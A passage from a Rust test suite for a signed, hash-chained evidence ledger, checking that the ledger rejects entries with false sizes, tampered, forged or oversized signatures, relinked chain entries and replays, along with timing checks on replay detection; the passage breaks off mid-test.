                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000000,
                trace_id: "size_trace_1".to_string(),
                epoch_id: 1,
                payload: serde_json::json!({
                    "large_field": "x".repeat(2000)  // 2KB actual data
                }),
                size_bytes: 0, // Lies about size
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
            // Entry claiming small size but containing large payload
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("size_lie_2".to_string()),
                decision_id: "size_manipulation_2".to_string(),
                decision_kind: DecisionKind::Deny,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000001,
                trace_id: "size_trace_2".to_string(),
                epoch_id: 1,
                payload: serde_json::json!({
                    "another_large_field": "y".repeat(3000)  // 3KB actual data
                }),
                size_bytes: 10, // Claims only 10 bytes
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
            // Entry claiming huge size but containing small payload
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("size_exaggerate".to_string()),
                decision_id: "size_manipulation_3".to_string(),
                decision_kind: DecisionKind::Quarantine,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000002,
                trace_id: "size_trace_3".to_string(),
                epoch_id: 1,
                payload: serde_json::json!({"small": "data"}), // Small payload
                size_bytes: 1000000,                           // Claims 1MB
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
        ];

        for manipulation_entry in manipulation_entries {
            let append_result = ledger.append(manipulation_entry.clone());

            match append_result {
                Ok(_) => {
                    // If append succeeded, verify size budget is computed correctly
                    let snapshot = ledger.snapshot();

                    if let Some((_, found_entry)) = snapshot
                        .entries
                        .iter()
                        .find(|(_, e)| e.decision_id == manipulation_entry.decision_id)
                    {
                        // Ledger should compute actual size, not trust provided size_bytes
                        let payload_json = serde_json::to_string(&found_entry.payload)
                            .expect("payload should serialize");
                        let actual_payload_size = payload_json.len();

                        // Size computation should be based on actual content
                        if actual_payload_size > 100 {
                            // Non-trivial size
                            assert!(
                                found_entry.size_bytes >= actual_payload_size / 2,
                                "Computed size should be reasonable for actual content"
                            );
                        }

                        // Very small payloads claiming huge sizes should be adjusted
                        if manipulation_entry.size_bytes == 1000000 && actual_payload_size < 100 {
                            assert!(
                                found_entry.size_bytes < 10000,
                                "Size should be adjusted for small payloads claiming huge sizes"
                            );
                        }
                    }

                    // Overall budget should be respected
                    let total_size: usize =
                        snapshot.entries.iter().map(|(_, e)| e.size_bytes).sum();

                    // Total should not grossly exceed configured limit
                    assert!(
                        total_size <= config_max_bytes * 5,
                        "Total size should not exceed 5x configured limit due to manipulation"
                    );
                }
                Err(_) => {
                    // Graceful rejection of size manipulation is expected
                }
            }
        }
    }

    // ── Signature Verification Tests ──────────────────────────────────

    #[test]
    fn chained_signatures_authenticate_the_root_and_each_predecessor() {
        let (signing_key, verifying_key) = test_keys();
        let mut root = test_entry("CHAIN-ROOT", 1);
        sign_chained_evidence_entry(&mut root, &signing_key);
        let mut second = test_entry("CHAIN-SECOND", 2);
        second.prev_entry_hash = evidence_entry_hash_hex(&root);
        sign_chained_evidence_entry(&mut second, &signing_key);

        for entry in [&root, &second] {
            assert!(evidence_entry_has_chained_signature(entry));
            verify_evidence_entry(entry, &verifying_key).expect("authentic chained entry");

            let mut changed_parent = entry.clone();
            changed_parent.prev_entry_hash = "f".repeat(64);
            assert_ne!(changed_parent.prev_entry_hash, entry.prev_entry_hash);
            assert!(
                verify_evidence_entry(&changed_parent, &verifying_key).is_err(),
                "both the empty genesis parent and each subsequent parent are authenticated"
            );

            let mut changed_decision = entry.clone();
            changed_decision.decision_id.push_str("-forged");
            assert!(
                verify_evidence_entry(&changed_decision, &verifying_key).is_err(),
                "binding the parent must retain authentication of the entry's contents"
            );
        }
    }

    #[test]
    fn chained_signatures_reject_middle_deletion_and_relinking() {
        let (signing_key, verifying_key) = test_keys();
        let mut entries = Vec::new();
        let mut previous_hash = String::new();
        for (id, epoch) in [("CHAIN-A", 1), ("CHAIN-B", 2), ("CHAIN-C", 3)] {
            let mut entry = test_entry(id, epoch);
            entry.prev_entry_hash = previous_hash;
            sign_chained_evidence_entry(&mut entry, &signing_key);
            verify_evidence_entry(&entry, &verifying_key).expect("original chain signature");
            previous_hash = evidence_entry_hash_hex(&entry);
            entries.push(entry);
        }

        // Remove B and rewrite C's visible link to A without the signing key.
        // The old unbound format authenticated this edited retained population.
        let mut retained = vec![entries[0].clone(), entries[2].clone()];
        retained[1].prev_entry_hash = evidence_entry_hash_hex(&retained[0]);
        assert_eq!(retained[1].signature, entries[2].signature);
        assert_eq!(
            retained[1].prev_entry_hash,
            evidence_entry_hash_hex(&retained[0]),
            "the attacker repaired the visible link"
        );
        assert!(evidence_entry_has_chained_signature(&retained[1]));
        verify_evidence_entry(&retained[0], &verifying_key).expect("retained root is authentic");
        assert!(
            verify_evidence_entry(&retained[1], &verifying_key).is_err(),
            "relinking a retained successor must require a new authentic signature"
        );

        sign_chained_evidence_entry(&mut retained[1], &signing_key);
        assert_ne!(retained[1].signature, entries[2].signature);
        assert_ne!(
            evidence_entry_hash_hex(&retained[1]),
            evidence_entry_hash_hex(&entries[2]),
            "an authorized different predecessor produces a different signed entry and chain head"
        );
    }

    #[test]
    fn chained_signature_versions_cannot_downgrade_or_wrap_legacy_signatures() {
        let (signing_key, verifying_key) = test_keys();
        let mut legacy = test_entry("SIGNATURE-VERSIONS", 1);
        sign_evidence_entry(&mut legacy, &signing_key);
        assert!(!evidence_entry_has_chained_signature(&legacy));
        verify_evidence_entry(&legacy, &verifying_key).expect("legacy standalone remains valid");

        let mut chained = legacy.clone();
        sign_chained_evidence_entry(&mut chained, &signing_key);
        verify_evidence_entry(&chained, &verifying_key).expect("supported chain version");
        let signature_hex = chained
            .signature
            .strip_prefix(CHAINED_EVIDENCE_SIGNATURE_PREFIX)
            .expect("chained signature prefix");
        for replacement in [
            signature_hex.to_string(),
            format!("chain-v2:{signature_hex}"),
            format!("CHAIN-V1:{signature_hex}"),
            format!("chain-v1:{}", legacy.signature),
            format!("chain-v1:{signature_hex}00"),
            "chain-v1:".to_string(),
        ] {
            let mut tampered = chained.clone();
            tampered.signature = replacement;
            assert!(
                verify_evidence_entry(&tampered, &verifying_key).is_err(),
                "a stripped, unknown, malformed, or legacy-wrapped signature must fail closed"
            );
        }

        let mut structurally_valid_forgery = chained;
        structurally_valid_forgery.signature = format!("chain-v1:{}", "0".repeat(128));
        assert!(evidence_entry_has_chained_signature(
            &structurally_valid_forgery
        ));
        assert!(
            verify_evidence_entry(&structurally_valid_forgery, &verifying_key).is_err(),
            "the public format predicate is not authentication"
        );
    }

    #[test]
    fn chained_append_rejects_missing_or_normalized_predecessors() {
        let (signing_key, verifying_key) = test_keys();
        let mut ledger =
            EvidenceLedger::with_verifying_key(LedgerCapacity::new(10, 100_000), verifying_key);
        let mut root = test_entry("APPEND-CHAIN-ROOT", 1);
        sign_chained_evidence_entry(&mut root, &signing_key);
        ledger.append(root).expect("append signed genesis");
        let snapshot = ledger.snapshot();
        let expected_parent = evidence_entry_hash_hex(&snapshot.entries[0].1);

        let uppercase_parent = expected_parent.to_uppercase();
        assert_ne!(uppercase_parent, expected_parent);
        for supplied_parent in [String::new(), uppercase_parent] {
            let mut next = test_entry("APPEND-CHAIN-SECOND", 2);
            next.prev_entry_hash = supplied_parent.clone();
            sign_chained_evidence_entry(&mut next, &signing_key);
            verify_evidence_entry(&next, &verifying_key)
                .expect("the supplied parent was signed correctly");
            let error = ledger
                .append(next)
                .expect_err("append cannot fill or normalize an authenticated parent");
            match error {
                LedgerError::HashChainBroken {
                    expected_hash,
                    provided_hash,
                } => {
                    assert_eq!(expected_hash, expected_parent);
                    assert_eq!(provided_hash, supplied_parent);
                }
                other => panic!("expected predecessor mismatch, got {other}"),
            }
            assert_eq!(
                ledger.len(),
                1,
                "rejected append does not mutate the ledger"
            );
        }

        let mut next = test_entry("APPEND-CHAIN-SECOND", 2);
        next.prev_entry_hash = expected_parent.clone();
        sign_chained_evidence_entry(&mut next, &signing_key);
        let expected_signature = next.signature.clone();
        ledger
            .append(next)
            .expect("append exact authenticated parent");
        let snapshot = ledger.snapshot();
        let stored = &snapshot.entries[1].1;
        assert_eq!(stored.prev_entry_hash, expected_parent);
        assert_eq!(stored.signature, expected_signature);
        verify_evidence_entry(stored, &verifying_key)
            .expect("server size accounting preserves the chained signature");
    }

    #[test]
    fn legacy_standalone_append_keeps_its_existing_signature_contract() {
        let (signing_key, verifying_key) = test_keys();
        let mut ledger =
            EvidenceLedger::with_verifying_key(LedgerCapacity::new(10, 100_000), verifying_key);
        let mut signatures = Vec::new();
        for (id, epoch) in [("LEGACY-A", 1), ("LEGACY-B", 2)] {
            let mut entry = test_entry(id, epoch);
            sign_evidence_entry(&mut entry, &signing_key);
            signatures.push(entry.signature.clone());
            ledger.append(entry).expect("legacy standalone append");
        }
        let snapshot = ledger.snapshot();
        assert!(!snapshot.entries[1].1.prev_entry_hash.is_empty());
        for ((_, entry), expected_signature) in snapshot.entries.iter().zip(&signatures) {
            assert_eq!(&entry.signature, expected_signature);
            assert!(!evidence_entry_has_chained_signature(entry));
            verify_evidence_entry(entry, &verifying_key)
                .expect("legacy predecessor assignment does not alter standalone authentication");
        }
    }

    #[test]
    fn test_signed_entry_accepted() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-SIGNED", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        let result = ledger.append(entry);
        assert!(result.is_ok(), "Properly signed entry should be accepted");
        assert_eq!(ledger.len(), 1);
    }

    #[test]
    fn replay_window_caches_timestamp_bytes_after_signed_append() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-REPLAY-BYTES", 7);
        sign_evidence_entry(&mut entry, &signing_key);
        let expected_signature =
            decode_replay_signature(&entry.signature).expect("signed test entry should decode");
        let expected_replay_key = replay_key(entry.timestamp_ms, &expected_signature);

        ledger.append(entry).expect("signed entry should append");

        let stored = ledger
            .seen_signatures
            .front()
            .expect("replay window should capture the signed append");
        assert_eq!(*stored, expected_replay_key);
    }

    #[test]
    fn sign_evidence_entry_matches_legacy_sign_bytes_output() {
        let (signing_key, _) = test_keys();
        let mut entry = test_entry("TEST-SIGN-PARITY", 1);

        let canonical_bytes = canonical_entry_bytes(&entry);
        let expected_signature =
            crate::supply_chain::artifact_signing::sign_bytes(&signing_key, &canonical_bytes);

        sign_evidence_entry(&mut entry, &signing_key);

        assert_eq!(
            entry.signature,
            hex::encode(expected_signature),
            "sign_evidence_entry must preserve the legacy signature byte contract"
        );
    }

    #[test]
    fn verify_evidence_entry_matches_legacy_artifact_signing_verifier_contract() {
        let (signing_key, verifying_key) = test_keys();
        let mut entry = test_entry("TEST-VERIFY-PARITY", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        let signature_bytes =
            decode_replay_signature(&entry.signature).expect("signed test entry should decode");
        let canonical_bytes = canonical_entry_bytes(&entry);

        assert!(
            crate::supply_chain::artifact_signing::verify_signature(
                &verifying_key,
                &canonical_bytes,
                &signature_bytes,
            )
            .is_ok()
        );
        verify_evidence_entry(&entry, &verifying_key).expect("optimized verifier should accept");

        let mut tampered = entry.clone();
        tampered.decision_id.push_str("-TAMPERED");
        let tampered_canonical_bytes = canonical_entry_bytes(&tampered);

        assert!(
            crate::supply_chain::artifact_signing::verify_signature(
                &verifying_key,
                &tampered_canonical_bytes,
                &signature_bytes,
            )
            .is_err()
        );

        let err = verify_evidence_entry(&tampered, &verifying_key)
            .expect_err("optimized verifier should reject tampered entry");
        assert!(err.to_string().contains("signature verification failed"));
    }

    #[test]
    fn test_unsigned_entry_rejected() {
        let (_, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let entry = test_entry("TEST-UNSIGNED", 1);
        // entry.signature is empty string - no signature

        let result = ledger.append(entry);
        assert!(result.is_err(), "Unsigned entry should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        // bd-o776s: an empty signature is now rejected up-front by the dedicated empty check
        // in `decode_replay_signature`, before any hex decoding is attempted.
        assert!(
            reason.contains("signature cannot be empty"),
            "Should fail on empty signature: {reason}"
        );

        assert_eq!(ledger.len(), 0);
    }

    #[test]
    fn test_tampered_signature_rejected() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-TAMPERED", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        // Tamper with the signature by flipping a bit
        let mut sig_bytes = hex::decode(&entry.signature)
            .unwrap_or_else(|_| panic!("Invalid hex in test signature"));
        if !sig_bytes.is_empty() {
            sig_bytes[0] ^= 0x01; // Flip a bit
            entry.signature = hex::encode(sig_bytes);
        }

        let result = ledger.append(entry);
        assert!(result.is_err(), "Tampered signature should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(
            reason.contains("signature verification failed"),
            "Should fail signature verification"
        );

        assert_eq!(ledger.len(), 0);
    }

    #[test]
    fn test_replay_attack_rejected() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        // Create and append first entry
        let mut entry1 = test_entry("TEST-REPLAY", 1);
        sign_evidence_entry(&mut entry1, &signing_key);

        let result1 = ledger.append(entry1.clone());
        assert!(result1.is_ok(), "First entry should be accepted");
        assert_eq!(ledger.len(), 1);

        // Try to append the exact same entry again (replay attack)
        let result2 = ledger.append(entry1.clone());
        assert!(result2.is_err(), "Replay attack should be rejected");

        let Err(LedgerError::ReplayAttack {
            timestamp_ms,
            signature,
        }) = result2
        else {
            assert!(false, "Should return ReplayAttack error");
            return;
        };
        assert_eq!(timestamp_ms, entry1.timestamp_ms);
        assert_eq!(signature, entry1.signature);

        assert_eq!(ledger.len(), 1, "Ledger should still have only one entry");
    }

    #[test]
    fn test_replay_attack_prevention_with_eviction() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(2, 100_000); // Only keep 2 entries
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        // Create and append first entry
        let mut entry1 = test_entry("TEST-REPLAY-EVICT-1", 1);
        sign_evidence_entry(&mut entry1, &signing_key);
        ledger
            .append(entry1.clone())
            .expect("First entry should succeed");

        // Create and append second entry
        let mut entry2 = test_entry("TEST-REPLAY-EVICT-2", 2);
        sign_evidence_entry(&mut entry2, &signing_key);
        ledger
            .append(entry2.clone())
            .expect("Second entry should succeed");

        // Create and append third entry (should evict entry1)
        let mut entry3 = test_entry("TEST-REPLAY-EVICT-3", 3);
        sign_evidence_entry(&mut entry3, &signing_key);
        ledger
            .append(entry3.clone())
            .expect("Third entry should succeed");

        assert_eq!(
            ledger.len(),
            2,
            "Should have 2 entries due to capacity limit"
        );
        assert_eq!(ledger.total_evicted(), 1, "Should have evicted 1 entry");

        // Now try to replay entry1 - should still fail because replay tracking
        // is independent from retained-entry eviction.
        let result = ledger.append(entry1.clone());
        assert!(
            result.is_err(),
            "Evicted entry replay should still be rejected"
        );
        assert!(
            matches!(result, Err(LedgerError::ReplayAttack { .. })),
            "Evicted replay should return ReplayAttack"
        );

        // But replaying entry2 should still fail (it's still in the ledger)
        let result2 = ledger.append(entry2.clone());
        assert!(result2.is_err(), "Entry still in ledger should fail replay");
    }

    #[test]
    fn test_different_signatures_same_timestamp_accepted() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        // Create two entries with same timestamp but different content
        let mut entry1 = test_entry("TEST-SAME-TIME-1", 1);
        sign_evidence_entry(&mut entry1, &signing_key);

        let mut entry2 = test_entry("TEST-SAME-TIME-2", 1); // Same epoch, different decision_id
        sign_evidence_entry(&mut entry2, &signing_key);

        // Both should be accepted because signatures are different
        let result1 = ledger.append(entry1);
        assert!(result1.is_ok(), "First entry should be accepted");

        let result2 = ledger.append(entry2);
        assert!(
            result2.is_ok(),
            "Second entry with same timestamp but different signature should be accepted"
        );

        assert_eq!(ledger.len(), 2);
    }

    #[test]
    fn test_canonical_entry_bytes_excludes_signature() {
        let mut entry1 = test_entry("TEST-CANONICAL", 1);
        let mut entry2 = entry1.clone();

        // Set different signatures
        entry1.signature = "signature1".to_string();
        entry2.signature = "signature2".to_string();

        // Canonical bytes should be the same (signature is excluded)
        let canonical1 = canonical_entry_bytes(&entry1);
        let canonical2 = canonical_entry_bytes(&entry2);

        assert_eq!(
            canonical1, canonical2,
            "Canonical bytes should exclude signature field"
        );
    }

    #[test]
    fn test_canonical_entry_bytes_uses_fixed_sha256_digest_width() {
        let entry = test_entry("TEST-CANONICAL-DIGEST", 1);
        assert_eq!(
            canonical_entry_bytes(&entry).len(),
            SHA256_DIGEST_BYTES,
            "canonical entry representation should stay a fixed-width SHA-256 digest"
        );
    }

    #[test]
    fn payload_hashing_matches_legacy_json_buffer_path() {
        let payload = serde_json::json!({
            "message": "trust-native runtime",
            "unicode": "🙂漢字",
            "nested": { "epoch": 7, "decision": "DEC-STREAM" },
            "items": [1, 2, 3, 4]
        });

        let mut buffered = Sha256::new();
        update_hash_serialized_json_len_prefixed(&mut buffered, &payload)
            .expect("payload serialization should succeed");
        let buffered_digest: [u8; SHA256_DIGEST_BYTES] = buffered.finalize().into();

        let payload_bytes =
            serde_json::to_vec(&payload).expect("payload serialization should succeed");
        let mut legacy = Sha256::new();
        legacy.update(
            u64::try_from(payload_bytes.len())
                .unwrap_or(u64::MAX)
                .to_le_bytes(),
        );
        legacy.update(&payload_bytes);
        let legacy_digest: [u8; SHA256_DIGEST_BYTES] = legacy.finalize().into();

        assert_eq!(
            buffered_digest, legacy_digest,
            "payload hashing must preserve the legacy JSON byte contract"
        );
    }

    #[test]
    fn pre_serialized_payload_bytes_match_legacy_canonical_and_entry_hash_paths() {
        let entry = make_signed_entry(
            "DEC-PAYLOAD-CACHE",
            17,
            &SigningKey::from_bytes(&[5_u8; 32]),
        );
        let payload_json_bytes =
            serde_json::to_vec(&entry.payload).expect("payload serialization should succeed");

        assert_eq!(
            canonical_entry_bytes(&entry),
            canonical_entry_bytes_with_payload_bytes(&entry, Some(payload_json_bytes.as_slice())),
            "pre-serialized payload bytes must preserve the canonical signing digest"
        );
        assert_eq!(
            compute_entry_hash_bytes(&entry),
            compute_entry_hash_bytes_with_payload_bytes(
                &entry,
                Some(payload_json_bytes.as_slice())
            ),
            "pre-serialized payload bytes must preserve the entry hash contract"
        );
    }

    #[test]
    fn pre_serialized_payload_size_matches_serde_json_struct_layout() {
        let mut entry = make_entry("DEC-\"ESCAPED\"-\\-UNICODE-🙂", 23);
        entry.schema_version = "evidence\tv1.0".to_string();
        entry.entry_id = Some("ENTRY-\"quoted\"-\\-漢字".to_string());
        entry.decision_time = "2026-04-23T12:00:00Z\tUTC".to_string();
        entry.trace_id = "trace-\\-\"-🙂".to_string();
        entry.payload = serde_json::json!({
            "nested": {
                "quoted": "\"value\"",
                "unicode": "🙂漢字",
                "array": [1, true, null, {"tab": "\t"}]
            }
        });
        entry.size_bytes = 12_345;
        entry.signature = "ab".repeat(64);
        entry.prev_entry_hash = "cd".repeat(32);

        let payload_json_bytes =
            serde_json::to_vec(&entry.payload).expect("payload serialization should succeed");

        assert_eq!(
            serialized_entry_size_with_payload_bytes(&entry, &payload_json_bytes),
            serde_json::to_string(&entry)
                .expect("entry serialization should succeed")
                .len(),
            "borrowed size accounting must stay byte-for-byte aligned with serde_json"
        );

        let (normalized, computed_size) =
            entry_with_server_computed_size_with_payload_bytes(entry, &payload_json_bytes);
        assert_eq!(
            computed_size,
            serde_json::to_string(&normalized)
                .expect("normalized entry serialization should succeed")
                .len(),
            "fixed-point size normalization must remain exact after avoiding the payload clone"
        );
    }

    #[test]
    fn test_canonical_entry_bytes_resists_entry_id_decision_id_boundary_collision() {
        let mut entry_a = test_entry("TEST-COLLISION-A", 1);
        entry_a.entry_id = Some("foo".to_string());
        entry_a.decision_id = "bar\0baz".to_string();

        let mut entry_b = entry_a.clone();
        entry_b.entry_id = Some("foo\0bar".to_string());
        entry_b.decision_id = "baz".to_string();

        let canonical_a = canonical_entry_bytes(&entry_a);
        let canonical_b = canonical_entry_bytes(&entry_b);

        assert_ne!(
            canonical_a, canonical_b,
            "length-prefixed framing must prevent entry_id/decision_id boundary collisions"
        );
    }

    #[test]
    fn test_canonical_entry_bytes_distinguishes_missing_and_empty_entry_id() {
        let mut missing_entry_id = test_entry("TEST-OPTION-FRAMING", 1);
        missing_entry_id.entry_id = None;

        let mut empty_entry_id = missing_entry_id.clone();
        empty_entry_id.entry_id = Some(String::new());

        assert_ne!(
            canonical_entry_bytes(&missing_entry_id),
            canonical_entry_bytes(&empty_entry_id),
            "canonical bytes must distinguish absent entry_id from present empty entry_id"
        );
    }

    #[test]
    fn test_wrong_verifying_key_rejected() {
        // bd-o776s: `test_keys()` is deterministic (always the [42; 32] pair), so the old
        // "different" verifying key was identical to the signing key and verification passed.
        // Sign with a genuinely different key so the mismatch is real.
        let wrong_signing_key = SigningKey::from_bytes(&[7u8; 32]);
        let (_, verifying_key) = test_keys(); // verifying key for the [42; 32] pair

        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-WRONG-KEY", 1);
        sign_evidence_entry(&mut entry, &wrong_signing_key);

        let result = ledger.append(entry);
        assert!(
            result.is_err(),
            "Entry signed with wrong key should be rejected"
        );

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(reason.contains("signature verification failed"));
    }

    // ── Signature Hex Decode DoS Regression Tests ──────────────────

    #[test]
    fn test_valid_128_char_signature_passes() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-VALID-SIG", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        // Valid Ed25519 signature is 64 bytes = 128 hex chars
        assert_eq!(
            entry.signature.len(),
            128,
            "Ed25519 signature should be exactly 128 hex chars"
        );

        let result = ledger.append(entry);
        assert!(result.is_ok(), "Valid 128-char signature should pass");
    }

    #[test]
    fn test_129_char_signature_rejected() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-129-CHAR", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        // Append one extra character to make it 129 chars
        entry.signature.push('a');
        assert_eq!(entry.signature.len(), 129);

        let result = ledger.append(entry);
        assert!(result.is_err(), "129-char signature should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(
                false,
                "Should return SignatureInvalid error for oversized signature"
            );
            return;
        };
        // bd-o776s: the hex length cap is now 256 chars (allowing up to 128 raw bytes), so a
        // 129-char signature is WITHIN the cap and is instead rejected as malformed hex — it
        // has an odd number of digits. (The dedicated 257-char test still covers the cap.)
        assert!(
            reason.contains("invalid hex signature"),
            "Should reject odd-length malformed hex: {reason}"
        );
    }

    #[test]
    fn test_large_hex_signature_rejected_fast() {
        let (_, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-LARGE-SIG", 1);
        // Create a 1MB hex string (would be 512KB when decoded)
        entry.signature = "a".repeat(1_000_000);

        let (result, elapsed) = measure_elapsed(|| ledger.append(entry));

        assert!(result.is_err(), "Large signature should be rejected");
        assert!(
            elapsed.as_millis() < 100,
            "Should fail quickly without attempting decode"
        );

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(
                false,
                "Should return SignatureInvalid error for oversized signature"
            );
            return;
        };
        assert!(
            reason.contains("signature hex too long"),
            "Should mention length cap"
        );
        assert!(reason.contains("1000000"), "Should mention actual length");
    }

    #[test]
    fn test_empty_signature_rejected() {
        let (_, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-EMPTY-SIG", 1);
        entry.signature = String::new(); // Empty signature

        let result = ledger.append(entry);
        assert!(result.is_err(), "Empty signature should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(
                false,
                "Should return SignatureInvalid error for empty signature"
            );
            return;
        };
        assert!(
            reason.contains("signature cannot be empty"),
            "Should mention empty signature"
        );
    }

    #[test]
    fn test_exactly_256_char_signature_allowed() {
        let (_, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-256-CHAR", 1);
        // Create exactly 256 hex chars (would decode to 128 bytes)
        entry.signature = "aa".repeat(128); // 256 chars total
        assert_eq!(entry.signature.len(), 256);

        let result = ledger.append(entry);
        // Should be rejected due to invalid hex/signature verification, but NOT due to length cap
        assert!(
            result.is_err(),
            "256-char invalid signature should be rejected"
        );

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(
            !reason.contains("signature hex too long"),
            "Should NOT mention length cap for 256 chars"
        );
        // Should fail on signature verification instead
    }

    #[test]
    fn test_257_char_signature_rejected_by_length_cap() {
        let (_, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-257-CHAR", 1);
        // Create 257 hex chars (exceeds 256 cap)
        entry.signature = "aa".repeat(128) + "a"; // 257 chars total
        assert_eq!(entry.signature.len(), 257);

        let result = ledger.append(entry);
        assert!(result.is_err(), "257-char signature should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(
            reason.contains("signature hex too long"),
            "Should mention length cap for 257 chars"
        );
        assert!(reason.contains("257"), "Should mention actual length");
    }

    // ── Constant-Time Replay Detection Regression Tests ────────────

    #[test]
    fn test_replay_detection_timing_regression_identical_signatures() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(100, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        // Add a known signature to the ledger
        let mut known_entry = test_entry("KNOWN-ENTRY", 1000);
        sign_evidence_entry(&mut known_entry, &signing_key);
        ledger
            .append(known_entry.clone())
            .expect("Known entry should succeed");

        // Time comparison with identical signature (replay attack).
        // bd-o776s: a replay key is (timestamp_ms, signature); the entry was stored with
        // timestamp_ms = epoch*1000 (== 1_000_000 here, via test_entry), so the replay query
        // must use that same timestamp rather than the bare epoch number.
        let (is_replay_identical, time_identical) = measure_elapsed(|| {
            ledger.is_replay_attack_ct(known_entry.timestamp_ms, &known_entry.signature)
        });

        assert!(
            is_replay_identical,
            "Identical signature should be detected as replay"
        );

        // Time comparison with different signature (not a replay)
        let different_signature = "ff".repeat(64); // Different signature
        let (is_replay_different, time_different) = measure_elapsed(|| {
            ledger.is_replay_attack_ct(known_entry.timestamp_ms, &different_signature)
        });

        assert!(
            !is_replay_different,
            "Different signature should not be detected as replay"
        );

        // Timing should be similar regardless of match/no-match to prevent timing attacks
        let timing_ratio = if time_identical < time_different {
            time_different.as_nanos() as f64 / time_identical.as_nanos() as f64
        } else {
            time_identical.as_nanos() as f64 / time_different.as_nanos() as f64
        };

        // Allow up to 3x timing difference (accounting for measurement noise)
        // In a real attack scenario, constant-time should be much tighter.
        // Wall-clock ratio bounds only hold on a quiesced host (bd-m87xv);
        // the measured comparison paths above run unconditionally.
        if !crate::testing::timing_assertions_enabled() {
            return;
        }
        assert!(
            timing_ratio < 3.0,
            "Timing difference too large: identical={}ns different={}ns ratio={}",
            time_identical.as_nanos(),
            time_different.as_nanos(),
            timing_ratio
        );
    }

    #[test]
    fn test_replay_detection_timing_regression_position_independence() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(100, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        // Add multiple known signatures to the ledger
        for i in 1..=50 {
            let mut entry = test_entry(&format!("ENTRY-{}", i), i);
            sign_evidence_entry(&mut entry, &signing_key);
            ledger.append(entry).expect("Entry should succeed");
        }

        // Test signature that differs in first byte vs last byte
        let base_signature = "42".repeat(64);
        let mut first_byte_diff = base_signature.clone();
        first_byte_diff.replace_range(0..2, "43");
        let mut last_byte_diff = base_signature.clone();
        last_byte_diff.replace_range((base_signature.len() - 2).., "43");

        // Warm caches so first-call L1/TLB misses do not skew the ratio.
        let _ = ledger.is_replay_attack_ct(9999, &base_signature);

        // Time comparison with first-byte difference
        let (is_replay_first, time_first) =
            measure_elapsed(|| ledger.is_replay_attack_ct(9999, &first_byte_diff));

        // Time comparison with last-byte difference
        let (is_replay_last, time_last) =
